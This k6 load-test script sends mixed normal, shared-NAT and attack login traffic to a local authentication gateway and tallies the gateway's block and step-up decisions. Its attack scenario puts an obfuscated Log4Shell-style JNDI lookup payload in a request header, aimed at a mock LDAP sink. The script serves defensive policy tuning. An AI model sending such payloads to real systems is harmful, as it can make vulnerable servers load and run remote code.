// 정상 90% + 공용 NAT 5% + 공격 5% 혼합 트래픽.
// 실행: k6 run -e BASE_URL=http://127.0.0.1:8080 -e POLICY=C ops-runner/k6/mixed-traffic.js
// 결과: ops-runner/results/summary-<POLICY>-<ts>.json  (/policy-tuning 스킬이 이 파일만 읽음)
import http from 'k6/http';
import { Counter } from 'k6/metrics';

const BASE = __ENV.BASE_URL || 'http://127.0.0.1:8080';
const POLICY = __ENV.POLICY || 'C';

// 판정 집계: 태그 group(normal|nat|attack) × decision(NORMAL|STEP_UP_REQUIRED|BLOCKED|REJECTED)
const decisions = new Counter('authguard_decisions');

export const options = {
  scenarios: {
    normal: { executor: 'constant-arrival-rate', rate: 90, timeUnit: '1s', duration: '1m', preAllocatedVUs: 50, exec: 'normal' },
    nat:    { executor: 'constant-arrival-rate', rate: 5,  timeUnit: '1s', duration: '1m', preAllocatedVUs: 10, exec: 'nat' },
    attack: { executor: 'constant-arrival-rate', rate: 5,  timeUnit: '1s', duration: '1m', preAllocatedVUs: 10, exec: 'attack' },
  },
};

function login(group, headers = {}) {
  const res = http.post(`${BASE}/api/auth/login`, JSON.stringify({ username: `u${__VU}`, password: 'pw' }), {
    headers: Object.assign({ 'Content-Type': 'application/json' }, headers),
    tags: { group },
  });
  let decision = 'REJECTED'; // NORMAL | STEP_UP_REQUIRED | BLOCKED | REJECTED(400)
  try { decision = res.json('decision') || decision; } catch (_) { /* 400 등 본문 없음 */ }
  decisions.add(1, { group, decision });
}

// TODO: 사용자별 X-Forwarded-For 로 실제 고객 분산을 흉내 내고, 게이트웨이의 clientKey 설계와 맞춘다.
export function normal() { login('normal'); }
export function nat() { login('nat', { 'X-Forwarded-For': '203.0.113.10' }); } // 사무실/카페 공용 IP 한 개 (문서용 TEST-NET-3)
export function attack() {
  login('attack', { 'User-Agent': 'artex-enrich/1.0', 'X-Api-Version': '${${lower:j}ndi:ldap://mock-ldap-sink:1389/a}' });
}

export function handleSummary(data) {
  const ts = new Date().toISOString().replace(/[:.]/g, '-');
  return { [`ops-runner/results/summary-${POLICY}-${ts}.json`]: JSON.stringify(data, null, 2) };
}
